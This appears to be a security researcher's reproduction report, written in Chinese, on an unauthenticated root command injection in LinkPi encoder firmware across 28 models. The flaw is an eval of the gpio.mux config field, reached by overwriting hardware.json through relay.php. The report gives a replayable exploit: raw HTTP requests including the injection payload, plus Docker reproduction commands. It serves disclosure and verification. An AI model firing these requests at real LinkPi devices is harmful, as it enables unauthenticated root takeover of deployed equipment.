# VULN-gpiosh-eval-hardware-cmd-injection —— LinkPi 20260930 多机型（28/28 机型 PASS，一 ID 一根因）：`/link/shell/gpio.sh` 对 `hardware.json` 的 `gpio.mux` 做 `eval`（relay.php 未认证写配置 → 启动时 root 命令注入）

> **一 ID 一根因**：同一 ID 跨机型为同一根因，CVE 申请计一个 CVE，受影响机型在 affected 中逐机型列出。本文件是它的聚合文档。

- **受影响机型（28/28，均 PASS）**：ahd01, c3531dv200, dec2, dp01, enc1, enc1pro, enc1v2, enc1v3, enc2, enc2v2_hi3531dv200, enc2v2_ss528, enc2v3, enc4_hi3531dv200, enc4_ss528, enc4s, enc4sp, enc5, enc5v2, enc8, enc9, encs1, encs1pro, encsh, encshv2, mini, rec1, uvc2, vga1
- **代表机型**：`enc2v3`（SS528V100）——本目录 `poc/VULN-gpiosh-eval-hardware-cmd-injection.py`、`evidence/VULN-gpiosh-eval-hardware-cmd-injection.pcap` 取自该机型
- **证据**：`evidence/VULN-gpiosh-eval-hardware-cmd-injection.pcap`（122 帧，sha256 `ac3c575851f3b9454a52c66ff6e7ada458a06c111f19096f587c24c90c5a73dc`，nonce `RV-73cdbf1eea16fec91b4832f9`）；`poc/VULN-gpiosh-eval-hardware-cmd-injection.py`
- **估计严重度**：9.8（CVSS:3.1/AV:N/AC:L/PR:N/UI:N/S:U/C:H/I:H/A:H）

## 受影响机型与逐机型证据（28/28）

| # | 机型 | 芯片 | 结论 | 校验时间 (UTC) | PCAP 帧数 | manifest 证据摘要 |
|---|---|---|---|---|---|---|
| 1 | ahd01 | HI3516CV610 | PASS | 2026-12-20T01:53:16Z | 122 | GET /config/gpio_c40c7459.txt -> 'uid=0(root) gid=0(audio) groups=0(audio)'; container-side source 192.168.65.1 |
| 2 | c3531dv200 | HI3531DV200 | PASS | 2026-12-20T02:34:03Z | 122 | GET /config/gpio_9c1b6acb.txt -> 'uid=0(root) gid=0(root) groups=0(root),1001(audio)'; container-side source 192.168.65.1 |
| 3 | dec2 | SS626V100 | PASS | 2026-12-20T03:32:59Z | 122 | GET /config/gpio_c6d98f51.txt -> 'uid=0(root) gid=0(audio) groups=0(audio)'; container-side source 192.168.65.1 |
| 4 | dp01 | SS524V100 | PASS | 2026-12-20T02:44:58Z | 134 | GET /config/gpio_30a3c9c1.txt -> 'uid=0(root) gid=0(audio) groups=0(audio)'; container-side source 192.168.65.1 |
| 5 | enc1 | HI3520DV400 | PASS | 2026-12-19T17:21:32Z | 134 | GET /config/gpio_ee1c583a.txt -> 'uid=0(root) gid=0(root) groups=0(root)'; container-side source 192.168.65.1 |
| 6 | enc1pro | SS928V100 | PASS | 2026-12-20T03:16:59Z | 124 | GET /config/gpio_cd209eb2.txt -> 'uid=0(root) gid=0 groups=0,1001(audio)'; container-side source 192.168.65.1 |
| 7 | enc1v2 | HI3520DV400 | PASS | 2026-12-20T02:10:45Z | 122 | GET /config/gpio_5d83aa9f.txt -> 'uid=0(root) gid=0(root) groups=0(root)'; container-side source 192.168.65.1 |
| 8 | enc1v3 | SS524V100 | PASS | 2026-12-20T01:24:11Z | 134 | GET /config/gpio_d76112d1.txt -> 'uid=0(root) gid=0(root) groups=0(root)'; gpio.mux persisted in /config/hardware.json; source 192.168.65.1 |
| 9 | enc2 | HI3531DV100 | PASS | 2026-12-20T02:07:50Z | 122 | GET /config/gpio_e5bd89ab.txt -> 'uid=0(root) gid=0(root) groups=0(root),1001(audio)'; container-side source 192.168.65.1 |
| 10 | enc2v2_hi3531dv200 | HI3531DV200 | PASS | 2026-12-20T02:11:44Z | 122 | GET /config/gpio_030872d2.txt -> 'uid=0(root) gid=0(root) groups=0(root),1001(audio)'; container-side source 192.168.65.1 |
| 11 | enc2v2_ss528 | SS528V100 | PASS | 2026-12-20T02:56:46Z | 122 | GET /config/gpio_e2140233.txt -> 'uid=0(root) gid=0 groups=0,1001(audio)'; container-side source 192.168.65.1 |
| 12 | enc2v3 | SS528V100 | PASS | 2026-12-20T03:28:31Z | 122 | GET /config/gpio_da724ce0.txt -> 'uid=0(root) gid=0 groups=0,1001(audio)'; container-side source 192.168.65.1 |
| 13 | enc4_hi3531dv200 | HI3531DV200 | PASS | 2026-12-20T02:24:23Z | 122 | GET /config/gpio_4ec42d82.txt -> 'uid=0(root) gid=0 groups=0,1001(audio)'; container-side source 192.168.65.1 |
| 14 | enc4_ss528 | SS528V100 | PASS | 2026-12-20T02:52:27Z | 122 | GET /config/gpio_e2f8882e.txt -> 'uid=0(root) gid=0 groups=0,1001(audio)'; container-side source 192.168.65.1 |
| 15 | enc4s | SS524V100 | PASS | 2026-12-20T02:29:20Z | 122 | GET /config/gpio_31eb7019.txt -> 'uid=0(root) gid=0(audio) groups=0(audio)'; container-side source 192.168.65.1 |
| 16 | enc4sp | SS528V100 | PASS | 2026-12-20T03:04:15Z | 122 | GET /config/gpio_18e1b194.txt -> 'uid=0(root) gid=0 groups=0,1001(audio)'; container-side source 192.168.65.1 |
| 17 | enc5 | HI3531DV100 | PASS | 2026-12-20T02:20:49Z | 134 | GET /config/gpio_eb386c9f.txt -> 'uid=0(root) gid=0 groups=0,1001(audio)'; container-side source 192.168.65.1 |
| 18 | enc5v2 | SS528V100 | PASS | 2026-12-20T04:00:52Z | 122 | GET /config/gpio_f5e5117c.txt -> 'uid=0(root) gid=0 groups=0,1001(audio)'; container-side source 192.168.65.1 |
| 19 | enc8 | SS528V100 | PASS | 2026-12-20T02:55:27Z | 122 | GET /config/gpio_d845cb5a.txt -> 'uid=0(root) gid=0 groups=0,1001(audio)'; container-side source 192.168.65.1 |
| 20 | enc9 | HI3531DV100 | PASS | 2026-12-20T02:18:28Z | 122 | GET /config/gpio_8f8d1ce7.txt -> 'uid=0(root) gid=0(root) groups=0(root),1001(audio)'; container-side source 192.168.65.1 |
| 21 | encs1 | SS524V100 | PASS | 2026-12-20T02:32:32Z | 134 | GET /config/gpio_bb655ede.txt -> 'uid=0(root) gid=0(root) groups=0(root)'; gpio.mux persisted in /config/hardware.json; source 192.168.65.1 |
| 22 | encs1pro | SS928V100 | PASS | 2026-12-20T03:21:55Z | 122 | GET /config/gpio_097191f0.txt -> 'uid=0(root) gid=0 groups=0,1001(audio)'; container-side source 192.168.65.1 |
| 23 | encsh | HI3521DV100 | PASS | 2026-12-20T02:03:48Z | 134 | GET /config/gpio_798bb24c.txt -> 'uid=0(root) gid=0(audio) groups=0(audio)'; container-side source 192.168.65.1 |
| 24 | encshv2 | SS524V100 | PASS | 2026-12-20T02:42:33Z | 122 | GET /config/gpio_d388ea2d.txt -> 'uid=0(root) gid=0(root) groups=0(root)'; container-side source 192.168.65.1 |
| 25 | mini | HI3516CV610 | PASS | 2026-12-20T01:35:33Z | 134 | GET /config/gpio_27f463e4.txt -> 'uid=0(root) gid=0(audio) groups=0(audio)'; container-side source 192.168.65.1 |
| 26 | rec1 | SS524V100 | PASS | 2026-12-20T02:44:29Z | 134 | GET /config/gpio_94f02347.txt -> 'uid=0(root) gid=0(root) groups=0(root)'; container-side source 192.168.65.1 |
| 27 | uvc2 | SS524V100 | PASS | 2026-12-20T02:40:55Z | 122 | GET /config/gpio_3ad58963.txt -> 'uid=0(root) gid=0(audio) groups=0(audio)'; container-side source 192.168.65.1 |
| 28 | vga1 | SS524V100 | PASS | 2026-12-20T04:00:41Z | 122 | GET /config/gpio_c288ed3a.txt -> 'uid=0(root) gid=0(root) groups=0(root)'; container-side source 192.168.65.1 |

> 逐机型的完整证据（pcap/poc/report/MANIFEST.json）保留在 28 个机型交付目录 `linkpi_<model>_20260930/`。

---

以下为代表机型 `enc2v3` 的完整复现报告（原文）：

## 1. 结论

**复现结果：PASS**

- 目标：LinkPi ENC2V3（SigmaStar SS528V100，ARM aarch64），固件 build **20260930**
  （镜像 digest：`sha256:64f3f575225ef0572a9ed45f2d5d011630ea49024c21da72d22fc4e61e08910f`）
- 组件：`/link/shell/gpio.sh` + `/link/config/hardware.json`（relay `conf/saveConfigFile`）
- 根因：
  - `gpio.sh` 启动时对 `hardware.json` 的 `gpio.mux` 字段执行 `eval`（拼接 shell 片段），配置内容可从 Web 端写入。
  - 未认证 `relay.php conf/saveConfigFile` 可整文件覆盖 `/link/config/hardware.json`。
- 触发：未认证 `POST /link/relay.php` 写 `hardware.json`，`gpio.mux` 含 `; <cmd> ;`；随后 `gpio.sh`（真机由 init.sh 第 19 行在开机时启动）执行 `eval` → root。
- 可观察现象（实测）：
  - `/config/hardware.json` 未认证直读（对照组能读到原始配置）；写入后 `GET /config/hardware.json` 可见注入的 `gpio.mux`。
  - `GET /config/gpio_030872d2.txt` 返回 `uid=0(root)`。
  - 注入的 `/proc/net/tcp` 显示来自 192.168.65.1 的 :80 连接。
- 证据：`evidence/VULN-gpiosh-eval-hardware-cmd-injection.pcap`（122 帧，sha256 `ac3c575851f3b9454a52c66ff6e7ada458a06c111f19096f587c24c90c5a73dc`）、`poc/VULN-gpiosh-eval-hardware-cmd-injection.py`、本报告
- 估计严重度：9.8（CVSS:3.1/AV:N/AC:L/PR:N/UI:N/S:U/C:H/I:H/A:H）

## 2. 前置条件与边界

- 真机时序：`init.sh` 第 19 行每次启动执行 `/link/shell/gpio.sh &`（root）；`eval gpio.mux` 只在 gpio.sh 启动时执行一次（随后进入 `while true` 循环）。因此真机路径：未认证写 `hardware.json` → 重启 → 开机 gpio.sh eval → root RCE。未认证重启入口 `relay.php system/systemReboot` 可达，但容器无 CAP_SYS_BOOT，未实测重启。
- 本实验容器内：镜像只起 php-fpm/nginx；用容器内 watcher（docker exec）等待 `hardware.json` 的 `gpio.mux` 出现 `;`，随即执行 `. /etc/profile; sh /link/shell/gpio.sh`（即 init.sh 第 19 行那一步）。镜像未改。
- ENC2V3 的 `hardware.json` 默认 `gpio.type` 为 `sysfs`、`gpio.mux` 为 `bspmm 0x010FF0048 0x1000`（走 sysfsGPIO 分支，与 himmGPIO 一样在函数开头用 eval 执行 gpio.mux）；`eval` 之后的 `/sys/class/gpio` 操作在容器内因无 sysfs 节点报错，但 eval 发生在其之前，注入已执行。
- 干净容器要求：gpio.sh 启动后常驻，一次容器只复现一次；本轮每次验证均用全新容器。
- 不依赖登录会话/凭据（除非本条另述）；不能从容器外直接访问 php-fpm（只听容器内 127.0.0.1:9000）。

## 3. 复现环境

- **固件**：`rootfs-enc2v3-20260930.zip`（192,650,390 字节，与 HTTP Content-Length 一致，
  下载于 2026-12-20，来源 `http://help.linkpi.cn:5735/upgrade/SS528/rootfs/rootfs-enc2v3-20260930.zip`；
  需经代理下载）
  - zip sha256：`7c27829c034662eba33ec65468fa1ba91c1a614a86ef9587eceed76ee4c83470`
  - 包内 `rootfs.ext4` 是 **Android sparse ext4 v1.0**（magic 0xed26ff3a，block=4096，total_blks=256000，
    4261 chunks，392,792,024 字节）sha256：`255d75174edeb9fa1063341b0b8dc28ee3fe019b2a235d88ae735ede8ad1162d`
  - 解包：`python3 tools/sparse_to_raw.py unz/rootfs.ext4 rootfs.raw`（raw 1000 MiB，sha256 `edb89e60a74eb09d039e2835994945c4068ad0ede730e794915a2a3db89dec83`）
    → `debugfs -R "rdump / extracted/rootfs" rootfs.raw`（e2fsprogs 1.47.4，
    `/opt/homebrew/opt/e2fsprogs/sbin/debugfs`）；包内另有 `kernel`、`u-boot.bin`、`record.ext4`、`update.bin` 等，
    未放进镜像。
  - 文件核对（对比同芯片 ENC2V2 SS528V100 20260930 的解包 rootfs）：全 rootfs 仅 13 个文件不同
    （`link/config/{fac,board.json,config.json,hardware.json,group.json,netManager.json}`、`link/config/default/`
    下对应 5 个、`link/script/developer/.git/{index,logs/HEAD}`；另有 enc2v2 残留 `.board.json.swp` 本机型没有）。
    `/link/webflex`（499 个文件）、`/usr/nginx/conf`、`/link/shell` 与 ENC2V2（SS528V100）逐字节一致
    （`diff -rq` 无差异）；`link/webflex/link/relay.php` md5 `49679cccf6860c9d75e3e23e1c1381e7`，
    `link/webflex/link/upgrade.php` md5 `c780e735676a9e0c1e34fc9413516c4f`。→ 既有 VULN 的 Web/脚本层根因原样存在。
- **镜像**：`linkpi-enc2v3:20260930`（完整镜像名带配置的 image_prefix）
  - digest：`sha256:64f3f575225ef0572a9ed45f2d5d011630ea49024c21da72d22fc4e61e08910f`
  - `FROM scratch`，根为厂商 ext4 rootfs 原样；**ARM aarch64**（glibc 2.29，`/lib/ld-linux-aarch64.so.1`）。
    宿主机同为 aarch64，但厂商静态二进制是自解包/自重定位启动，在 Apple-silicon 的 Docker VM CPU 上直接执行会
    SIGILL；因此厂商 php-fpm / nginx 都经 `qemu-aarch64-static`（7.2.22，Debian arm64 `qemu-user-static` 包）运行。
  - 启动：`docker run -itdP <image>`（仅发布 80/tcp；php-fpm 只听容器内 127.0.0.1:9000，未发布）。
  - 厂商配置原样：`/usr/php/sbin/php-fpm -R -p /usr/php -c /usr/php/etc/php.ini`（PHP 8.0.28，php-fpm 以 root `-R` 运行）；
    `/usr/nginx/sbin/nginx -p /usr/nginx`（nginx **1.22.1** + nginx-http-flv-module **1.2.4**）。
  - `/usr/nginx/sbin/nginx` 是 lab wrapper（`exec /qemu-aarch64-static /usr/nginx/sbin/nginx.bin "$@"`），
    厂商原二进制未改保留为 `nginx.bin`（sha256 `2f747d4e3e2a6ed905db3c5418ca351c2d778e26d8dd312cd5e46650d9a0c038`）。
    原因：php-fpm 在 qemu-user 下的 `exec()` 是宿主 execve，直接跑静态自解包 nginx 会 SIGILL，
    `relay.php root/setLphAuth` 的 `nginx -s reload` 必须经 wrapper 回到 qemu。
  - `HEALTHCHECK` 请求 `/login.php` 并要求 200；`verify-image.sh` 实测 `VERIFY_IMAGE: PASS`
    （/login.php -> HTTP 200，9132B，title LinkPi）。
- **本机型特征**（对比同芯片 ENC2V2 SS528V100 20260930）：
  1. 芯片 **SigmaStar SS528V100**，**ARM aarch64**（glibc 2.29）；
  2. `/link/webflex`（499 个文件）、`/usr/nginx/conf`、`/link/shell` 与 ENC2V2（SS528V100）逐字节一致 → Web 层根因原样存在；
  3. **BusyBox v1.31.1**（2023-01-30 15:39:25 CST，md5 `3497401985270feb47a4fe20fe9d207b`）——
     `tar` 拒绝 symlink 成员；
  4. PHP 8.0.28 → `VULN-lph-login-typejuggling-auth-bypass` 仍可达；
  5. **有 `/link/bin/Monitor`**：`app.sh` 的 `mk_mon_monitor` 只对 HI3521DV100 / 3531DV100 / 3531DV200 / 3516CV610
     跳过 Monitor，`chip=SS528V100` 会启动 `sleep 3 && /link/bin/Monitor` → `/RPC6`(7020) 有后端。
     `VULN-jsonrpc-null-deref-dos` 按 ENC4S/ENC1 口径打 `/RPC6` Monitor（基线 `remote.getState`）实测 PASS；
  6. `/link/bin` 集合：Encoder、Logger、Monitor、NetManager、OLED、PortCtrl、PTZ、Scriptor、TFT、gdb、mqtt、rtc、sls、
     frpc、avahi-daemon、dbus-daemon、`onvif/`（`onvif_srvd`、`wsdd`）；
  7. `/etc/group`：`root::0:`，`audio:x:1001:root` → BusyBox `id` 输出
     `uid=0(root) gid=0(root) groups=0(root),1001(audio)`（gid 仍是 0，组名 root）；
  8. `service.json` 一致：telnet/ssh/php/nginx/crond/onvif/ndi/sls=true，frp/trans=false；
     `hardware.json`：fac=`ENC2V3`，model=`ENC2V3`，chip=`SS528V100`，`gpio.type`=sysfs、
     `gpio.mux`=`bspmm 0x010FF0048 0x1000`、`gpio.index`=`201`；`interfaceV` 为 HDMI-A / HDMI-B；
     `extraVo`=`HDMI2`、`eth1`=false、`remote`=true、`button`=false（ENC2V2 为 `extraVo`=VGA、`eth1`=true、`remote`=false）。
- **与真实设备的差异**：设备内核/驱动/视频采集未启动，仅用户态 Web 栈；`192.168.88.88` 别名未复刻；
  容器内未还原 uid/gid（全部 root 运行，不影响）；未启动的 vendor daemon 在各条报告 §4 用 `docker exec`
  按 `init.sh` / `app.sh` 的方式临时拉起（见该条说明）。

- 本轮改动：无镜像改动；用 docker exec 挂一个等待 `hardware.json` 的 `gpio.mux` 含 `;` 后执行 `gpio.sh` 的 watcher（等价于重启后 init.sh 第 19 行）。

## 4. 复现步骤（可重跑）

```bash
docker run -itdP --name linkpi_enc2v3_20260930 linkpi-enc2v3:20260930
PORT=$(docker port linkpi_enc2v3_20260930 80/tcp | sed 's/.*://')
# 等 nginx/php 就绪：curl --noproxy '*' -s -o /dev/null -w '%{http_code}' http://127.0.0.1:$PORT/login.php -> 200
docker exec -d linkpi_enc2v3_20260930 sh -c '. /etc/profile; i=0; while [ $i -lt 900 ]; do mux=$(jq -r ".gpio.mux // empty" /link/config/hardware.json 2>/dev/null); case "$mux" in *\;*) break;; esac; sleep 0.2; i=$((i+1)); done; . /etc/profile; sh /link/shell/gpio.sh > /tmp/gpio.log 2>&1'
bash $KIT/scripts/repro-verify.sh poc/VULN-gpiosh-eval-hardware-cmd-injection.py \
    --target "http://127.0.0.1:$PORT" --cve VULN-gpiosh-eval-hardware-cmd-injection \
    --capture-port "$PORT" --iface lo0 --timeout 120 --project . --force
# 末行 REPRO_VERIFY: PASS
```

PoC 请求序列（本次运行经 nginx 发布端口实测；`frames` 为 PCAP 帧号）：

| 帧 | 方法/路径 | 状态 | 响应体长度 |
|---|---|---|---|
| 5 | `GET /dashboard.php` | 302 |  |
| 13 | `GET /dashboard.php` | 302 |  |
| 25 | `GET /config/gpio_da724ce0.txt` | 404 | 153 |
| 37 | `GET /config/hardware.json` | 200 | 1139 |
| 50 | `POST /link/relay.php` | 200 |  |
| 63 | `GET /config/hardware.json` | 200 | 859 |
| 75 | `GET /config/gpio_da724ce0.txt` | 404 | 153 |
| 87 | `GET /config/gpio_da724ce0.txt` | 200 | 39 |
| 99 | `GET /config/gpio_src_a13af7d9.txt` | 200 | 2850 |
| 115 | `GET /dashboard.php` | 302 |  |

## 关键步骤 HTTP 报文

以下报文取自本次复现的抓包（抓包文件见 §5）；`Host` 已改为设备占位地址 `192.168.1.20`（原抓包为 `127.0.0.1:<随机端口>`），其余请求行、请求头与 body 均与 PoC 实际发出的字节一致（body 逐字节相同；`X-Repro-Nonce` 为本次运行的 nonce）。可直接粘贴进 Burp Repeater / Proxy 的 Raw 编辑器重放。

### 第 1 步：对照：未登录访问 Web UI

```http
GET /dashboard.php HTTP/1.1
Accept-Encoding: identity
Host: 192.168.1.20
User-Agent: Python-urllib/3.14
X-Repro-Nonce: RV-73cdbf1eea16fec91b4832f9
Connection: close
```

**关键响应**：

```http
HTTP/1.1 302 Found
Content-Type: text/html; charset=UTF-8
Set-Cookie: PHPSESSID=75725a9420e0c82f5885e3715d7ebc16; path=/
Location: /login.php
```

### 第 2 步：读取：`GET /config/hardware.json`（未认证，配置原样）

```http
GET /config/hardware.json HTTP/1.1
Accept-Encoding: identity
Host: 192.168.1.20
User-Agent: Python-urllib/3.14
X-Repro-Nonce: RV-73cdbf1eea16fec91b4832f9
Connection: close
```

**关键响应**：

```http
HTTP/1.1 200 OK
Content-Type: application/json

{
    "fac":"ENC2V3",
    "model":"ENC2V3",
    "chip":"SS528V100",
    "interfaceV":[
        {"name":"HDMI-A","type":"HDMI"},
        {"name":"HDMI-B","type":"HDMI"}
    ],
    "capability":{
        "decode":{
            "channels":8
        },
        "encode":{
            "maxSize":"4K",
            "maxPixel":7…
```

### 第 3 步：触发：未认证 `POST /link/relay.php` → `conf/saveConfigFile` 把 `gpio.mux` 写成注入串（写 `/link/config/hardware.json`）

```http
POST /link/relay.php HTTP/1.1
Accept-Encoding: identity
Content-Length: 1071
Host: 192.168.1.20
User-Agent: Python-urllib/3.14
Content-Type: application/json
X-Repro-Nonce: RV-73cdbf1eea16fec91b4832f9
Connection: close

{"url": "conf/saveConfigFile", "data": {"path": "config/hardware.json", "data": "{\"fac\": \"ENC2V3\", \"model\": \"ENC2V3\", \"chip\": \"SS528V100\", \"interfaceV\": [{\"name\": \"HDMI-A\", \"type\": \"HDMI\"}, {\"name\": \"HDMI-B\", \"type\": \"HDMI\"}], \"capability\": {\"decode\": {\"channels\": 8}, \"encode\": {\"maxSize\": \"4K\", \"maxPixel\": 746496000, \"BFrame\": false}, \"maxInput\": \"4K30\", \"maxOutput\": \"4K60\", \"extraVo\": \"HDMI2\", \"eth1\": false}, \"function\": {\"record\": true, \"carousel\": true, \"overlay\": true, \"dhcp\": true, \"wifi\": true, \"videoOut\": true, \"line\": true, \"mix\": true, \"portCtrl\": true, \"ndi\": true, \"srt\": true, \"hls\": true, \"serialport\": true, \"button\": false, \"intercom\": true, \"remote\": true, \"rtspAuth\": true, \"netPic\": true}, \"other\": {\"help\": \"120.78.2.184\"}, \"gpio\": {\"type\": \"sysfs\", \"name\": \"gpio25_1\", \"mux\": \"id > /link/config/gpio_da724ce0.txt; cat /proc/net/tcp > /link/config/gpio_src_a13af7d9.txt; #\", \"index\": \"201\"}, \"usb\": {\"lnk\": \"1-1\"}}"}}
```

**关键响应**：

```http
HTTP/1.1 200 OK
Content-Type: text/html; charset=UTF-8

{
    "result": "OK"
}
```

注：写完后由容器内 `sh /link/shell/gpio.sh`（PoC 用 docker exec 触发；等价于设备上改配置后 gpio.sh 被调用）执行 `eval`，把 `gpio.mux` 拼进 shell。

### 第 4 步：读回：`GET /config/gpio_<hex>.txt` → `uid=0(root)`

```http
GET /config/gpio_da724ce0.txt HTTP/1.1
Accept-Encoding: identity
Host: 192.168.1.20
User-Agent: Python-urllib/3.14
X-Repro-Nonce: RV-73cdbf1eea16fec91b4832f9
Connection: close
```

**关键响应**：

```http
HTTP/1.1 200 OK
Content-Type: text/plain

uid=0(root) gid=0 groups=0,1001(audio)
```

### 第 5 步：来源：`GET /config/gpio_src_<hex>.txt`

```http
GET /config/gpio_src_a13af7d9.txt HTTP/1.1
Accept-Encoding: identity
Host: 192.168.1.20
User-Agent: Python-urllib/3.14
X-Repro-Nonce: RV-73cdbf1eea16fec91b4832f9
Connection: close
```

**关键响应**：

```http
HTTP/1.1 200 OK
Content-Type: text/plain

  sl  local_address rem_address   st tx_queue rx_queue tr tm->when retrnsmt   uid  timeout inode
   7: 050011AC:0050 0141A8C0:7970 01 00000000:00000000 00:00000000 00000000     0        0 454878477 2 00000000da41e0dd 20 4 31 10 -1
```

## 5. 判定依据（证据）

- `evidence/VULN-gpiosh-eval-hardware-cmd-injection.pcap`：**122 帧**；sha256 `ac3c575851f3b9454a52c66ff6e7ada458a06c111f19096f587c24c90c5a73dc`
- nonce：`RV-73cdbf1eea16fec91b4832f9`（MANIFEST 同名；PCAP 原始字节出现 **9** 次，即带 `X-Repro-Nonce` 的请求数）
- 抓包：iface `lo0`，filter `tcp port 57898`（宿主发布端口），状态目录 `~/.cache/vuln-repro-capture/`
- 本次 PoC 检查项（repro-verify 输出，原样）：

| 判定 | 检查项（repro-verify 解析的 PoC 输出） |
|---|---|
| PASS | `control: GET /dashboard.php -> 302 login.php (UI is session gated): HTTP 302 Location='/login.php'` |
| PASS | `control: GET /config/gpio_da724ce0.txt -> 404 before trigger: HTTP 404` |
| PASS | `read: GET /config/hardware.json (unauthenticated) returns the config JSON: HTTP 200 keys=['fac', 'model', 'chip', 'interfaceV', 'capability', 'function', 'other', 'gpio']` |
| PASS | `trigger: POST /link/relay.php conf/saveConfigFile writes /link/config/hardware.json: HTTP 200 body[:80]='{\n    "result": "OK"\n}'` |
| PASS | `persist: GET /config/hardware.json shows the injected gpio.mux: HTTP 200` |
| PASS | `verify: GET /config/gpio_da724ce0.txt -> uid=0(root) (gpio.sh eval of gpio.mux): HTTP 200 body='uid=0(root) gid=0 groups=0,1001(audio)'` |
| PASS | `source: injected /proc/net/tcp snapshot shows ESTABLISHED :80 from non-loopback peer: peers=[('172.17.0.5', 80, '192.168.65.1', 31088)]` |
| PASS | `control: GET /dashboard.php after trigger -> still 302 (web tier unaffected): HTTP 302 Location='/login.php'` |

- 注：Docker Desktop 的端口转发使宿主侧抓包两端均为 127.0.0.1；容器侧真实来源由 PoC 注入读出的 `/proc/net/tcp` 或 PHP `REMOTE_ADDR` 证明（192.168.65.1，非回环）。

## 6. 对照与判定标准

见 §5 检查项表：对照组（无触发输入时被拒绝/文件不存在）+ 触发 + 可从他处复核的落盘证据（`/link/config/<probe>` 读回 `uid=0(root)` 或 webshell 回显）。HTTP 200 不单独作为成功依据，须有业务体/落盘内容。

## 7. 没测 / 未成功的部分（如实边界）

- 真机重启路径。
- 真机 himm/sysfs 分支的实际硬件操作。
- **扩展检索**：本轮是多 CVE/多条目迁移轮，不满足 WORKFLOW §8.1「只给一个 CVE 种子」的扩展条件，未运行 `nvd-search.sh`（见本次会话汇总）。
- **宿主环境**：macOS（bash 3.2、无 GNU `timeout`，`preflight.sh` 的 `os`/`bash` 项必然 FAIL；构建目录内放了 `timeout` shim 供 capture 脚本调用）；docker/dumpcap/tshark 可用，动态验证由 `repro-verify.sh` 实际跑通。
- **可疑内容**：固件文件中未发现要求改变流程/泄露文件的指令性文本。

## 8. 参考

- ENC1 同源交付（代码级分析、源码行号、完整同类列表）：`/Users/xuan/SEC/chat/linkpi_enc1_20260930/REPORT-VULN-gpiosh-eval-hardware-cmd-injection.md`
